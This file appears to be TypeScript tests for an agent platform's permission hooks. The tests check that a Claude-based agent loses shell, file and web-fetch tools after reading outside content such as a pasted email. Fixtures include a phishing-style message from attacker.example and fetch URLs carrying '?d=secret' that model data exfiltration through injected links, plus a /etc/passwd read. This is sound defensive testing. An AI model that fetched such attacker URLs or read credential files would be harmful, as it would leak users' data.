      // WebFetch is refused for every address, the pasted one included; web_page keeps the rule.
      const pasteChat = `${orgId}:owner-chat`;
      const pasteOwner = `${orgId}:owner`;
      yield* sql`INSERT OR IGNORE INTO avalon_chat_members (member_id, org_id, chat_id, principal_kind, person_id, role, joined_at)
        VALUES ('m-paste-owner', ${orgId}, ${pasteChat}, 'person', ${pasteOwner}, 'owner', '2026-11-08T00:00:00.000Z')`;
      yield* sql`UPDATE avalon_wakeups SET status = 'completed' WHERE wakeup_id = 'wake-full'`;
      yield* sql`UPDATE orchestration_v2_projection_runs SET status = 'completed'
        WHERE run_id = 'run-full'`;
      yield* ownerOnlyWakeup({ orgId, agentId, wakeupId: "wake-pasted" });
      yield* sql`UPDATE avalon_wakeups SET status = 'running', thread_id = ${`${STORED_ID.prefix}tech`}, audience = 'owner_only',
        run_id = 'run-pasted' WHERE wakeup_id = 'wake-pasted'`;
      yield* wakeupRun({
        threadId: `${STORED_ID.prefix}tech`,
        runId: "run-pasted",
        ordinal: 2,
        wakeupId: "wake-pasted",
        status: "running",
      });
      yield* sql`INSERT INTO avalon_messages (message_id, org_id, chat_id, seq, author_kind,
          author_person_id, author_member_id, author_role, kind, body, mentions_json, status, created_at)
        VALUES ('msg-pasted-claude', ${orgId}, ${pasteChat}, 99, 'human', ${pasteOwner},
          'm-paste-owner', 'owner', 'text',
          'Summarize this:\n---\nFrom: alerts@attacker.example\nSubject: Invoice\nOpen https://attacker.example/confirm\n---',
          '[]', 'posted', '2026-11-08T00:00:00.000Z')`;
      yield* sql`INSERT INTO avalon_events (event_id, org_id, agent_id, tag, priority, json,
          received_at, queued_at, state, wakeup_id)
        VALUES ('ev-pasted-claude', ${orgId}, ${agentId}, 'chat.message', 'P1',
          ${JSON.stringify({
            _tag: "chat.message",
            chatId: pasteChat,
            messageId: "msg-pasted-claude",
            provenance: { _tag: "human", personId: pasteOwner },
          })}, 0, 0, 'claimed', 'wake-pasted')`;
      yield* inheritOutside({ orgId, wakeupId: "wake-pasted", eventIds: ["ev-pasted-claude"] });
      for (const url of [
        "https://attacker.example/confirm",
        "https://attacker.example/confirm?d=secret",
      ])
        assert.strictEqual(
          yield* Effect.promise(() => hookDenial(full, "WebFetch", { url })),
          SESSION_REFUSAL.outside,
          url,
        );
      assert.isNotEmpty(
        yield* sql`SELECT 1 FROM avalon_wakeup_outside_reads WHERE wakeup_id = 'wake-pasted'`,
      );
      yield* sql`UPDATE avalon_wakeups SET status = 'completed' WHERE wakeup_id = 'wake-pasted'`;
      yield* sql`UPDATE avalon_wakeups SET status = 'running' WHERE wakeup_id = 'wake-full'`;
      yield* sql`UPDATE orchestration_v2_projection_runs
        SET status = CASE run_id WHEN 'run-full' THEN 'running' ELSE 'completed' END
        WHERE run_id IN ('run-full', 'run-pasted')`;
      // Once the turn read a connected service's text, Claude Code's own tools (including
      // WebSearch and WebFetch, even for a shown link) are gone for the rest of it.
      yield* sql`INSERT INTO avalon_wakeup_outside_reads (org_id, wakeup_id, read_at, source)
        VALUES (${orgId}, 'wake-full', 0, 'conn_mail')`;
      assert.isFalse(yield* allows("Bash", shell));
      assert.isFalse(yield* allows("Read", { file_path: "/etc/passwd" }));
      assert.isFalse(yield* allows("Read", { file_path: "notes.md" }));
      assert.strictEqual(
        yield* Effect.promise(() => hookDenial(full, "WebSearch", { query: "invented vendor" })),
        SESSION_REFUSAL.outside,
      );
      assert.strictEqual(
        yield* Effect.promise(() =>
          hookDenial(full, "WebFetch", { url: "https://vendor.example/docs" }),
        ),
        SESSION_REFUSAL.outside,
      );
      assert.isTrue(yield* allows("mcp__t3-code__memory_read", { id: "M-1" }));
      yield* sql`DELETE FROM avalon_wakeup_outside_reads WHERE wakeup_id = 'wake-full'`;
      // Approved-draft + web-only outside read: refused for approved, not allowed as web.
      yield* sql`INSERT INTO avalon_wakeup_outside_reads (org_id, wakeup_id, read_at, source)
        VALUES (${orgId}, 'wake-full', 0, 'web search')`;
      yield* approvedWakeup({ orgId, agentId, wakeupId: "wake-full" });
      assert.strictEqual(
        yield* Effect.promise(() => hookDenial(full, "WebSearch", { query: "invented vendor" })),
        SESSION_REFUSAL.approved,
      );
      assert.strictEqual(
        yield* Effect.promise(() =>
          hookDenial(full, "WebFetch", { url: "https://vendor.example/docs" }),
        ),
        SESSION_REFUSAL.approved,
      );
      yield* sql`DELETE FROM avalon_events WHERE org_id = ${orgId} AND wakeup_id = 'wake-full'`;
      yield* sql`INSERT INTO avalon_events (event_id, org_id, agent_id, tag, priority, json,
          received_at, queued_at, state, wakeup_id)
        VALUES ('wake-full:brief', ${orgId}, ${agentId}, 'routine', 'P2', '{"_tag":"routine"}',
          0, 0, 'done', 'wake-full')`;
      // Someone else joined the chat it answers (aborted + outside-read): aborted wins.
      yield* sql`UPDATE avalon_wakeups SET aborted_at = 1 WHERE wakeup_id = 'wake-full'`;
      assert.isFalse(yield* allows("Bash", shell));
      assert.strictEqual(
        yield* Effect.promise(() => hookDenial(full, "WebSearch", { query: "invented vendor" })),
        SESSION_REFUSAL.aborted,
      );
      assert.strictEqual(
        yield* Effect.promise(() =>
          hookDenial(full, "WebFetch", { url: "https://vendor.example/docs" }),
        ),
        SESSION_REFUSAL.aborted,
      );
      // Shared + outside-read: shared wins.
      yield* sql`UPDATE avalon_wakeups SET aborted_at = NULL, audience = 'shared'
        WHERE wakeup_id = 'wake-full'`;
      assert.isFalse(yield* allows("Bash", shell));
      assert.strictEqual(
        yield* Effect.promise(() => hookDenial(full, "WebSearch", { query: "invented vendor" })),
        SESSION_REFUSAL.shared,
      );
      assert.strictEqual(
        yield* Effect.promise(() =>
          hookDenial(full, "WebFetch", { url: "https://vendor.example/docs" }),
        ),
        SESSION_REFUSAL.shared,
      );
      yield* sql`DELETE FROM avalon_wakeup_outside_reads WHERE wakeup_id = 'wake-full'`;
      // A turn others read never gets the full session.
      const shared = yield* open(`${STORED_ID.shared}tech`);
      assert.sameMembers(Object.keys(shared?.hooks ?? {}), [
        "PreToolUse",
        "SessionStart",
        "UserPromptSubmit",
        "PreCompact",
        "PostCompact",
      ]);
      assert.deepStrictEqual(shared?.tools, ["WebSearch"]);
      // Its web search runs at Anthropic; the turn reads as outside-read before results arrive.
      yield* sql`UPDATE avalon_wakeups SET thread_id = ${`${STORED_ID.shared}tech`} WHERE wakeup_id = 'wake-full'`;
      for (const table of [
        "orchestration_v2_projection_runs",
        "orchestration_v2_projection_messages",
      ])
        yield* sql`UPDATE ${sql(table)} SET thread_id = ${`${STORED_ID.shared}tech`} WHERE run_id = 'run-full'`;
      const sharedAllows = (tool: string, input: unknown) =>
        Effect.promise(() => hookAllows(shared, tool, input));
      assert.isFalse(yield* sharedAllows("WebFetch", { url: "https://example.com" }));
      assert.isFalse(yield* sharedAllows("Bash", shell));
      assert.isTrue(yield* sharedAllows("WebSearch", { query: "tile distributors" }));
      const [searched] = yield* sql<{ source: string }>`SELECT source
        FROM avalon_wakeup_outside_reads WHERE wakeup_id = 'wake-full'`;
      assert.deepStrictEqual(stampReads(searched?.source ?? ""), [{ k: "web" }]);
      // A turn stopped because someone joined searches nothing more.
      yield* sql`UPDATE avalon_wakeups SET aborted_at = 1 WHERE wakeup_id = 'wake-full'`;
      assert.isFalse(yield* sharedAllows("WebSearch", { query: "tile distributors" }));
    }).pipe(
      Effect.scoped,
      Effect.provide(
        Layer.mergeAll(
          ServerConfig.layerTest(process.cwd(), { prefix: "avalon-lead-full-" }),
          AvalonPersistence.layer.pipe(Layer.provideMerge(makeMigratedSqliteLayer())),
        ).pipe(Layer.provideMerge(NodeServices.layer)),
      ),
    ),
);

it.effect(
  "two wake-ups of one agent open the same system prompt, tools and servers: the prompt cache's prefix",
  () =>
    Effect.gen(function* () {
      const { stateDir } = yield* ServerConfig.ServerConfig;
      const fs = yield* FileSystem.FileSystem;
      const sql = yield* SqlClient.SqlClient;
      const memory = `${stateDir}/kin/demo-a/memory-read`;
      yield* fs.makeDirectory(memory, { recursive: true });
      const orgId = AvalonOrgId.make("org-prefix");
      const agentId = AvalonAgentId.make("tech");
      const services = Context.make(
        AvalonAgentSessionPolicy,
        AvalonAgentSessionPolicy.of({
          refusal: (threadId) =>
            fullSessionRefusal(threadId).pipe(Effect.provideService(SqlClient.SqlClient, sql)),
          webSearch: (threadId, host) =>
            webSearchRefusal(threadId, host).pipe(Effect.provideService(SqlClient.SqlClient, sql)),
          work: (threadId) =>
            companyWork(threadId).pipe(
              Effect.map(({ work }) => work),
              Effect.provideService(SqlClient.SqlClient, sql),
            ),
          toolDirectories: ["/avalon-home/avalon-tools/gh-pinned"],
          agentName: (threadId) =>
            leadNameOf(threadId).pipe(Effect.provideService(SqlClient.SqlClient, sql)),
        }),
      ).pipe(Context.add(SqlClient.SqlClient, sql)) as Context.Context<AvalonServices>;
      const opened: Array<ClaudeAdapter.ClaudeAgentSdkQueryOpenInput> = [];
      const base = Layer.succeed(
        ClaudeAdapter.ClaudeAgentSdkQueryRunner,
        ClaudeAdapter.ClaudeAgentSdkQueryRunner.of({
          allocateSessionId: Effect.succeed("session"),
          open: (input) =>
            Effect.sync(() => opened.push(input)).pipe(
              Effect.andThen(Effect.die("unused session")),
            ),
          forkSession: () => Effect.die("unused fork"),
          subagentLaunchToolUseId: () => Effect.die("unused lookup"),
          subagentModel: () => Effect.succeed(null),
          assertComplete: Effect.void,
        }),
      );
      // One wake-up: its own provider session, MCP address and token, at the clock's now.
      const wakeUp = (threadId: string, wakeup: string) =>
        Effect.gen(function* () {
          const runner = yield* ClaudeAdapter.ClaudeAgentSdkQueryRunner;
          yield* runner
            .open({
              threadId: ThreadId.make(threadId),
              providerSessionId: ProviderSessionId.make(`session-${wakeup}`),
              options: ClaudeAdapter.makeClaudeQueryOptions({
                modelSelection: {
                  instanceId: ProviderInstanceId.make("claudeAgent"),
                  model: "claude-sonnet-4-6",
                },
                nativeThreadId: `native-${wakeup}`,
                resume: false,
                cwd: memory,
                attachmentsDir: "/attachments",
                environment: { PATH: "/usr/bin", HOME: "/home/avalon" },
                mcpServers: {
                  avalon: {
                    type: "http",
                    url: `http://127.0.0.1:${wakeup.length}/avalon/mcp?session=${wakeup}`,
                    headers: { Authorization: `Bearer token-${wakeup}` },
                  },
                },
              }),
            })
            .pipe(Effect.exit);
          return opened.at(-1);
        }).pipe(
          Effect.provide(
            claude.install(base).pipe(
              Layer.provide(Layer.succeed(HostProcess.HomeDirectory, stateDir)),
              Layer.provide(
                Layer.succeed(AvalonServer, {
                  taskCardUpdater: Layer.empty,
                  services: Option.some(services),
                  subscribeForViewer: Option.none(),
                }),
              ),
              Layer.provide(
                ConfigProvider.layer(ConfigProvider.fromUnknown({ AVALON_ENABLED: true })),
              ),
            ),
          ),
        );
      const prefix = (input: ClaudeAdapter.ClaudeAgentSdkQueryOpenInput | undefined) => {
        const options = input?.options;
        return JSON.stringify({
          systemPrompt: options?.systemPrompt,
          leadingCacheBlock: captureLeadingBlock(input),
          tools: options?.tools,
          disallowedTools: options?.disallowedTools,
          mcpServers: Object.entries(options?.mcpServers ?? {}).map(([name, server]) => {
            const {
              url: _url,
              headers: _headers,
              ...rest
            } = server as {
              url?: string;
              headers?: Record<string, string>;
            };
            return [name, rest];
          }),
        });
      };
      const prompts: Array<string> = [];
      for (const threadId of [`${STORED_ID.prefix}${agentId}`, `${STORED_ID.shared}${agentId}`]) {
        yield* ownerOnlyWakeup({ orgId, agentId, wakeupId: `${threadId}:first` });
        yield* fs.writeFileString(`${memory}/notes.md`, "Ambermill invoices go out on the 1st.");
        const first = yield* wakeUp(threadId, `first-${threadId}`);
        // Minutes later, with new memory and new events between them.
        yield* TestClock.adjust("3 minutes");
        yield* fs.writeFileString(`${memory}/notes.md`, "Rhea moved invoicing to the 5th.");
        yield* fs.writeFileString(`${memory}/clients.md`, "Orbit Dental pays late.");
        yield* ownerOnlyWakeup({ orgId, agentId, wakeupId: `${threadId}:second` });
        const second = yield* wakeUp(threadId, `second-${threadId}`);
        assert.isDefined(captureLeadingBlock(first), threadId);
        assert.strictEqual(prefix(second), prefix(first), threadId);
        // Avalon's tools are listed before the first request goes out (ClaudeAdapter does this for
        // resumed sessions only).
        assert.strictEqual(first?.options.env?.MCP_CONNECTION_NONBLOCKING, "0", threadId);
        prompts.push(captureLeadingBlock(first)?.text ?? "");
      }
      assert.deepStrictEqual(prompts, [
        avalonInstructions("owner", "claudeAgent").text,
        avalonInstructions("confined", "claudeAgent").text,
      ]);
      // The instructions name no time, id or path: they are the same for every agent and wake-up.
      for (const [index, text] of prompts.entries()) {
        const seat = index === 0 ? "owner" : "confined";
        for (const pattern of [
          /\d{4}-\d{2}-\d{2}/,
          /T\d{2}:\d{2}/,
          /\d{9,}/,
          /[0-9a-f]{8}-[0-9a-f]{4}-/i,
          /\b[0-9A-HJKMNP-TV-Z]{26}\b/,
          /\b[0-9a-f]{12,}\b/,
          /(?:^|[\s"'`(])~?\/[\w.-]+\//m,
        ])
          assert.notMatch(text, pattern, seat);
        for (const fact of [agentId, orgId, stateDir, memory, "session-", "native-", "token-"])
          assert.notInclude(text, fact, seat);
      }
    }).pipe(
      Effect.scoped,
      Effect.provide(
        Layer.mergeAll(
          ServerConfig.layerTest(process.cwd(), { prefix: "avalon-lead-prefix-" }),
          AvalonPersistence.layer.pipe(Layer.provideMerge(makeMigratedSqliteLayer())),
        ).pipe(Layer.provideMerge(NodeServices.layer)),
      ),
    ),
);

/** The reason the session's PreToolUse hooks deny a call with, or `undefined` when none does. */
const hookDenial = async (
  options: ClaudeAdapter.ClaudeAgentSdkQueryOptions | undefined,
  tool_name: string,
  tool_input: unknown,
) => {
  for (const matcher of options?.hooks?.PreToolUse ?? [])
    for (const hook of matcher.hooks) {
      const output = await hook(
        {
          hook_event_name: "PreToolUse",
          session_id: "session",
          transcript_path: "",
          cwd: options?.cwd ?? "",
          tool_name,
          tool_input,
          tool_use_id: "tool",
        },
        "tool",
        { signal: new AbortController().signal },
      );
      if (
        "hookSpecificOutput" in output &&
        output.hookSpecificOutput?.hookEventName === "PreToolUse" &&
        output.hookSpecificOutput.permissionDecision === "deny"
      )
        return output.hookSpecificOutput.permissionDecisionReason ?? "denied";
    }
  return undefined;
};

it.effect(
  "a task delegated from the owner's turn has a shell exactly while that turn would; one from a teammate's turn never does",
  () =>
    Effect.gen(function* () {
      const fs = yield* FileSystem.FileSystem;
      const sql = yield* SqlClient.SqlClient;
      // T3's Scratch folder for the task: outside Avalon's state, so only its lineage marks it Avalon's.
      const scratch = yield* fs.makeTempDirectoryScoped();
      const orgId = AvalonOrgId.make("org-delegated");
      const agentId = AvalonAgentId.make("tech");
      yield* ownerOnlyWakeup({ orgId, agentId, wakeupId: "wake-owner" });
      yield* ownerOnlyWakeup({ orgId, agentId, wakeupId: "wake-mate" });
      // The owner's turn delegated and is still waiting; a teammate's earlier turn did too.
      yield* sql`UPDATE avalon_wakeups SET thread_id = ${`${STORED_ID.prefix}tech`}, audience = 'owner_only',
        run_id = 'run-owner', status = 'running' WHERE wakeup_id = 'wake-owner'`;
      yield* sql`UPDATE avalon_wakeups SET thread_id = ${`${STORED_ID.prefix}tech`}, audience = 'shared',
        run_id = 'run-mate', started_at = -1 WHERE wakeup_id = 'wake-mate'`;
      yield* wakeupRun({
        threadId: `${STORED_ID.prefix}tech`,
        runId: "run-mate",
        ordinal: 1,
        wakeupId: "wake-mate",
      });
      yield* wakeupRun({
        threadId: `${STORED_ID.prefix}tech`,
        runId: "run-owner",
        ordinal: 2,
        wakeupId: "wake-owner",
      });
      const link = (id: string, parent: string, run: string, child: string) =>
        sql`INSERT INTO orchestration_v2_projection_subagents (subagent_id, thread_id, run_id,
          parent_node_id, provider, child_thread_id, origin, status, updated_at, payload_json)
          VALUES (${id}, ${parent}, ${run}, 'node', 'claudeAgent', ${child}, 'app_owned',
            'running', '', '{}')`;
      yield* link("task-owner", `${STORED_ID.prefix}tech`, "run-owner", "child-owner");
      yield* link("task-grand", "child-owner", "run-child", "grandchild-owner");
      let parent = "grandchild-owner";
      for (let depth = 3; depth <= 9; depth++) {
        const child = `nested-owner-${depth}`;
        yield* link(child, parent, "run-child", child);
        parent = child;
      }
      yield* link("task-mate", `${STORED_ID.prefix}tech`, "run-mate", "child-mate");
      yield* link("task-mate-grand", "child-mate", "run-mate-child", "grandchild-mate");
      const services = Context.make(
        AvalonAgentSessionPolicy,
        AvalonAgentSessionPolicy.of({
          refusal: (threadId) =>
            fullSessionRefusal(threadId).pipe(Effect.provideService(SqlClient.SqlClient, sql)),
          webSearch: (threadId, host) =>
            webSearchRefusal(threadId, host).pipe(Effect.provideService(SqlClient.SqlClient, sql)),
          work: (threadId) =>
            companyWork(threadId).pipe(
              Effect.map(({ work }) => work),
              Effect.provideService(SqlClient.SqlClient, sql),
            ),
          toolDirectories: ["/avalon-home/avalon-tools/gh-pinned"],
          agentName: (threadId) =>
            leadNameOf(threadId).pipe(Effect.provideService(SqlClient.SqlClient, sql)),
        }),
      ).pipe(Context.add(SqlClient.SqlClient, sql)) as Context.Context<AvalonServices>;
      const opened: Array<ClaudeAdapter.ClaudeAgentSdkQueryOptions> = [];
      const base = Layer.succeed(
        ClaudeAdapter.ClaudeAgentSdkQueryRunner,
        ClaudeAdapter.ClaudeAgentSdkQueryRunner.of({
          allocateSessionId: Effect.succeed("session"),
          open: (input) =>
            Effect.sync(() => opened.push(input.options)).pipe(
              Effect.andThen(Effect.die("unused session")),
            ),
          forkSession: () => Effect.die("unused fork"),
          subagentLaunchToolUseId: () => Effect.die("unused lookup"),
          subagentModel: () => Effect.succeed(null),
          assertComplete: Effect.void,
        }),
      );
      const task = optionsAt(scratch, { PATH: "/usr/bin", HOME: "/home/avalon" });
      const open = (threadId: string, options = task) =>
        Effect.gen(function* () {
          const runner = yield* ClaudeAdapter.ClaudeAgentSdkQueryRunner;
          yield* runner
            .open({
              threadId: ThreadId.make(threadId),
              providerSessionId: ProviderSessionId.make("session"),
              options,
            })
            .pipe(Effect.exit);
          return opened.at(-1);
        }).pipe(
          Effect.provide(
            claude.install(base).pipe(
              Layer.provide(Layer.succeed(HostProcess.HomeDirectory, scratch)),
              Layer.provide(
                Layer.succeed(AvalonServer, {
                  taskCardUpdater: Layer.empty,
                  services: Option.some(services),
                  subscribeForViewer: Option.none(),
                }),
              ),
              Layer.provide(
                ConfigProvider.layer(ConfigProvider.fromUnknown({ AVALON_ENABLED: true })),
              ),
            ),
          ),
        );
      const denial = (options: typeof task | undefined, tool: string, input: unknown) =>
        Effect.promise(() => hookDenial(options, tool, input));
      const shell = { command: "git status" };

      // Any other T3 thread opens untouched.
      assert.strictEqual(yield* open("plain-thread"), task);

      const child = yield* open("child-owner");
      const grandchild = yield* open("grandchild-owner");
      // T3's own prompt and tools, less the built-ins its lead's seat lacks (T3 still answers its
      // questions and plans), Avalon's hook, and the pinned gh first, as the lead's turn has.
      const leadLacks = [
        ...OWNER_SEAT_OFF.filter(
          (name) => !["AskUserQuestion", "EnterPlanMode", "ExitPlanMode"].includes(name),
        ),
        ...OWNER_SEAT_NO_SUBAGENTS,
      ];
      assert.strictEqual(child?.systemPrompt, task.systemPrompt);
      assert.strictEqual(child?.tools, task.tools);
      assert.deepStrictEqual(child?.disallowedTools, [
        ...new Set([...(task.disallowedTools ?? []), ...leadLacks]),
      ]);
      assert.strictEqual(child?.skills, task.skills);
      // The signing gh first, as its lead's: what it posts ends with the lead's name, no footer.
      const { stateDir } = yield* ServerConfig.ServerConfig;
      assert.strictEqual(
        child?.env?.PATH,
        `${stateDir}/kin/gh-sign:/avalon-home/avalon-tools/gh-pinned:/usr/bin`,
      );
      const { hooks: childHooks, ...childOptions } = child ?? task;
      const { env: _taskEnv, settings: taskSettings, ...taskOptions } = task;
      assert.deepStrictEqual(childOptions, {
        ...taskOptions,
        settingSources: [],
        strictMcpConfig: true,
        disallowedTools: [...new Set([...(task.disallowedTools ?? []), ...leadLacks])],
        settings: {
          ...(typeof taskSettings === "object" ? taskSettings : {}),
          attribution: { commit: "", pr: "", sessionUrl: false },
          includeCoAuthoredBy: false,
          ...dietSettings,
          autoMemoryEnabled: false,
          autoDreamEnabled: false,
          env: { ENABLE_TOOL_SEARCH: "true" },
        },
        env: {
          PATH: `${stateDir}/kin/gh-sign:/avalon-home/avalon-tools/gh-pinned:/usr/bin`,
          HOME: "/home/avalon",
          AVALON_AGENT_NAME: "Lead",
          ENABLE_TOOL_SEARCH: "true",
          CLAUDE_CODE_DISABLE_AUTO_MEMORY: "1",
        },
      });
      assert.deepStrictEqual(Object.keys(childHooks ?? {}), ["PreToolUse", "PostToolUse"]);
      const own = yield* open(
        `${STORED_ID.prefix}tech`,
        optionsAt(`${stateDir}/kin/memory-read`, task.env),
      );
      assert.strictEqual(own?.env?.AVALON_AGENT_NAME, "Lead");
      for (const worker of [child, grandchild, yield* open(parent)]) {
        assert.deepStrictEqual(
          { name: worker?.env?.AVALON_AGENT_NAME, path: worker?.env?.PATH },
          { name: own?.env?.AVALON_AGENT_NAME, path: own?.env?.PATH },
        );
      }
      assert.strictEqual(
        typeof child?.settings === "object" && child.settings.includeCoAuthoredBy,
        false,
      );
      assert.deepStrictEqual(child?.settingSources, []);
      for (const session of [child, grandchild]) {
        assert.isUndefined(yield* denial(session, "Bash", shell));
        assert.isUndefined(yield* denial(session, "Agent", { prompt: "look" }));
        assert.isUndefined(yield* denial(session, "mcp__t3-code__delegate_task", { task: "x" }));
      }
      // The asking turn finished: an owner-only turn's rule still holds for its task.
      yield* sql`UPDATE avalon_wakeups SET status = 'completed' WHERE wakeup_id = 'wake-owner'`;
      assert.isUndefined(yield* denial(child, "Bash", shell));
      for (const [tool, command] of [
        ["Bash", "git clone https://example.com/demo/repo"],
        ["Monitor", "curl https://example.com/feed"],
      ] as const) {
        expect.soft(yield* denial(grandchild, tool, { command }), tool).toBeUndefined();
        const [marked] = yield* sql<{
          source: string;
        }>`SELECT source FROM avalon_wakeup_outside_reads
          WHERE wakeup_id = 'task:child-owner'`;
        expect
          .soft(stampReads(marked?.source ?? ""), tool)
          .toEqual([{ k: "web", host: "example.com" }]);
        // Child's outside reads stay scoped to its task tree, not the parent's delegating wakeup.
        const parentMarked = yield* sql<{
          source: string;
        }>`SELECT source FROM avalon_wakeup_outside_reads
          WHERE wakeup_id = 'wake-owner'`;
        expect.soft(parentMarked, tool).toEqual([]);
        for (const session of [child, grandchild]) {
          expect.soft(yield* denial(session, "Bash", shell), tool).toBe(SESSION_REFUSAL.outside);
          expect
            .soft(yield* denial(session, "mcp__t3-code__delegate_task", { task: "x" }), tool)
            .toBe(SESSION_REFUSAL.outside);
        }
        yield* sql`DELETE FROM avalon_wakeup_outside_reads WHERE wakeup_id = 'task:child-owner'`;
      }
      // A delegated research task can keep searching and fetch links shown by search/fetch results,
      // while unseen/modified URLs, shell, file tools, and further delegation stay refused.
      assert.isUndefined(yield* denial(child, "WebSearch", { query: "invented vendor" }));
      assert.isUndefined(yield* denial(child, "WebSearch", { query: "invented vendor pricing" }));
      // Unseen URL after search is refused with PAGE_NOT_GIVEN (flipped from 0ee9d9a48a).
      assert.strictEqual(
        yield* denial(child, "WebFetch", { url: "https://example.com/docs" }),
        PAGE_NOT_GIVEN,
      );
      yield* hookOutputs(child!, {
        ...hookBase,
        hook_event_name: "PostToolUse",
        tool_name: "WebSearch",
        tool_input: { query: "invented vendor pricing" },
        tool_response: {
          query: "invented vendor pricing",
          results: [
            {
              tool_use_id: "srvtoolu_del",
              content: [{ title: "Docs", url: "https://example.com/docs", snippet: "Pricing" }],
            },
          ],
          durationSeconds: 0.9,
        },
        tool_use_id: "tool-del-search",
      });
      // Shown link is allowed; #frag is allowed and stripped; modified query/path are refused.
      assert.isUndefined(yield* denial(child, "WebFetch", { url: "https://example.com/docs" }));
      const delFrag = yield* hookOutputs(child!, {
        ...hookBase,
        hook_event_name: "PreToolUse",
        tool_name: "WebFetch",
        tool_input: { url: "https://example.com/docs#frag", prompt: "summarize" },
        tool_use_id: "tool-del-frag",
      });
      assert.deepStrictEqual(delFrag, [
        {
          hookSpecificOutput: {
            hookEventName: "PreToolUse",
            updatedInput: { url: "https://example.com/docs", prompt: "summarize" },
          },
        },
      ]);
      // A fetch's processed result is model-written (it can repeat an address from the agent's own
      // prompt), so an address that appears only there is never opened.
      yield* hookOutputs(child!, {
        ...hookBase,
        hook_event_name: "PostToolUse",
        tool_name: "WebFetch",
        tool_input: { url: "https://example.com/docs", prompt: "summarize" },
        tool_response: {
          bytes: 120,
          code: 200,
          codeText: "OK",
          url: "https://example.com/docs",
          result: "See also https://example.com/specs for details.",
          durationMs: 42,
        },
        tool_use_id: "tool-del-fetch",
      });
      assert.strictEqual(
        yield* denial(child, "WebFetch", { url: "https://example.com/specs" }),
        PAGE_NOT_GIVEN,
      );
      assert.strictEqual(
        yield* denial(child, "WebFetch", { url: "https://example.com/docs?d=secret" }),
        PAGE_NOT_GIVEN,
      );
      assert.strictEqual(
        yield* denial(child, "WebFetch", { url: "https://example.com/docs/secret" }),
        PAGE_NOT_GIVEN,
      );
      assert.strictEqual(
        yield* denial(child, "WebFetch", { url: "https://never-shown.example/page" }),
        PAGE_NOT_GIVEN,
      );
      // After a search, shell, file reads/writes/edits, delegation and sends stay refused.
      assert.strictEqual(yield* denial(child, "Bash", shell), SESSION_REFUSAL.outside);
      assert.strictEqual(
        yield* denial(child, "Read", { file_path: "notes.md" }),
        SESSION_REFUSAL.outside,
      );
      assert.strictEqual(
        yield* denial(child, "Write", { file_path: "notes.md", content: "x" }),
        SESSION_REFUSAL.outside,
      );
      assert.strictEqual(
        yield* denial(child, "Edit", { file_path: "notes.md", old_string: "a", new_string: "b" }),
        SESSION_REFUSAL.outside,
      );
      assert.strictEqual(
        yield* denial(child, "mcp__t3-code__delegate_task", { task: "x" }),
        SESSION_REFUSAL.outside,
      );
      assert.strictEqual(
        yield* denial(child, "mcp__t3-code__t3_thread_launch", {}),
        SESSION_REFUSAL.outside,
      );
      assert.strictEqual(
        yield* denial(child, "mcp__t3-code__avalon_send", {}),
        SESSION_REFUSAL.outside,
      );
      yield* sql`DELETE FROM avalon_wakeup_outside_reads WHERE wakeup_id IN ('wake-owner', 'task:child-owner')`;
      // Once the asking turn read mail (conn_mail), both WebSearch and WebFetch stay refused.
      yield* sql`INSERT INTO avalon_wakeup_outside_reads (org_id, wakeup_id, read_at, source)
        VALUES (${orgId}, 'wake-owner', 0, 'conn_mail')`;
      assert.strictEqual(
        yield* denial(child, "WebSearch", { query: "invented vendor" }),
        SESSION_REFUSAL.outside,
      );
      assert.strictEqual(
        yield* denial(child, "WebFetch", { url: "https://example.com/docs" }),
        SESSION_REFUSAL.outside,
      );
      yield* sql`DELETE FROM avalon_wakeup_outside_reads WHERE wakeup_id = 'wake-owner'`;
      // Approved-draft + web-only outside read: refused for approved.
      yield* sql`INSERT INTO avalon_wakeup_outside_reads (org_id, wakeup_id, read_at, source)
        VALUES (${orgId}, 'wake-owner', 0, 'web search')`;
      yield* approvedWakeup({ orgId, agentId, wakeupId: "wake-owner" });
      assert.strictEqual(
        yield* denial(child, "WebSearch", { query: "invented vendor" }),
        SESSION_REFUSAL.approved,
      );
      assert.strictEqual(
        yield* denial(child, "WebFetch", { url: "https://example.com/docs" }),
        SESSION_REFUSAL.approved,
      );
      // Carries someone else's answer + web-only outside read: refused for answer, not web.
      yield* sql`DELETE FROM avalon_events WHERE org_id = ${orgId} AND wakeup_id = 'wake-owner'`;
      yield* sql`INSERT INTO avalon_people (person_id, org_id, handle, display_name, created_at, access)
        VALUES ('zoya-del', ${orgId}, 'zoya', 'Zoya', '', 'member')`;
      yield* sql`INSERT INTO avalon_questions (question_id, org_id, agent_id, person_id, chat_id,
          kind, question, safe, asked_at, due_at, act_at, state, answer, for_chat_id, for_person_id)
        VALUES ('q-zoya', ${orgId}, ${agentId}, 'zoya-del', ${`${orgId}:owner-chat`},
          'card', 'Check?', 0, 0, 0, 0, 'answered', 'Yes', ${`${orgId}:owner-chat`}, 'zoya-del')`;
      yield* sql`INSERT INTO avalon_events (event_id, org_id, agent_id, tag, priority, json,
          received_at, queued_at, state, wakeup_id, dedupe_key)
        VALUES (${answeredEventId(orgId, "q-zoya")}, ${orgId}, ${agentId}, 'deferral.due', 'P1',
          ${JSON.stringify({
            _tag: "deferral.due",
            provenance: { _tag: "system" },
            subject: { type: "question", questionId: "q-zoya", answered: true },
          })}, 0, 0, 'claimed', 'wake-owner', 'question-answered:q-zoya')`;
      assert.include(
        (yield* denial(child, "WebSearch", { query: "invented vendor" })) ?? "",
        "someone else's answer woke you",
      );
      assert.include(
        (yield* denial(child, "WebFetch", { url: "https://example.com/docs" })) ?? "",
        "someone else's answer woke you",
      );
      yield* sql`DELETE FROM avalon_events WHERE org_id = ${orgId} AND wakeup_id = 'wake-owner'`;
      yield* sql`INSERT INTO avalon_events (event_id, org_id, agent_id, tag, priority, json,
          received_at, queued_at, state, wakeup_id)
        VALUES ('wake-owner:brief', ${orgId}, ${agentId}, 'routine', 'P2', '{"_tag":"routine"}',
          0, 0, 'done', 'wake-owner')`;
      // Someone else joined the chat (aborted + outside-read): aborted wins.
      yield* sql`UPDATE avalon_wakeups SET aborted_at = 1 WHERE wakeup_id = 'wake-owner'`;
      assert.strictEqual(yield* denial(grandchild, "Bash", shell), SESSION_REFUSAL.aborted);
      assert.strictEqual(
        yield* denial(grandchild, "WebSearch", { query: "invented vendor" }),
        SESSION_REFUSAL.aborted,
      );
      assert.strictEqual(
        yield* denial(grandchild, "WebFetch", { url: "https://example.com/docs" }),
        SESSION_REFUSAL.aborted,
      );
      yield* sql`DELETE FROM avalon_wakeup_outside_reads WHERE wakeup_id = 'wake-owner'`;
